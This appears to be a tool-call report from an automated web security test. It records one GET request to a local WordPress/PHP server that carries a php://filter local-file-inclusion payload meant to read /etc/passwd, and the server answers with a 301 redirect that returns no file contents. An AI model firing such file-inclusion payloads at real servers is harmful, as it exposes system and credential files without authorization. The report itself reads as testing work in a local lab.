# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-11
- **Identifier**: php_wrapper_filter_test
- **Call ID**: 3EskRX6aaF9VGmidPzCDn7Yxy88

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: file=php://filter/read=convert.base64-encode/resource=/etc/passwd
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32905/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32905/)
[info] request packet (254 bytes):
GET /?file=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2Fetc%2Fpasswd HTTP/1.1
Host: 127.0.0.1:32905
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32905 is open
[info] dns: 323ns, connect: 739.513µs, server: 56.405864ms, total: 57.811456ms
[info] response: HTTP/1.1 301 Moved Permanently (body size: 0)
[info] request packet [size:254] saved to /home/djx/yakit-projects/temp/http-request-1934108989.txt
[info] response packet [size:327] saved to /home/djx/yakit-projects/temp/http-response-2112594496.txt
[info] response packet (327 bytes):
HTTP/1.1 301 Moved Permanently
Date: Tue, 09 Jun 2026 03:10:57 GMT
Server: Apache/2.4.67 (Debian)
X-Powered-By: PHP/8.3.31
X-Redirect-By: WordPress
Location: http://127.0.0.1/?file=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2Fetc%2Fpasswd
Content-Type: text/html; charset=UTF-8
Content-Length: 0


``````````

## STDERR

(empty)
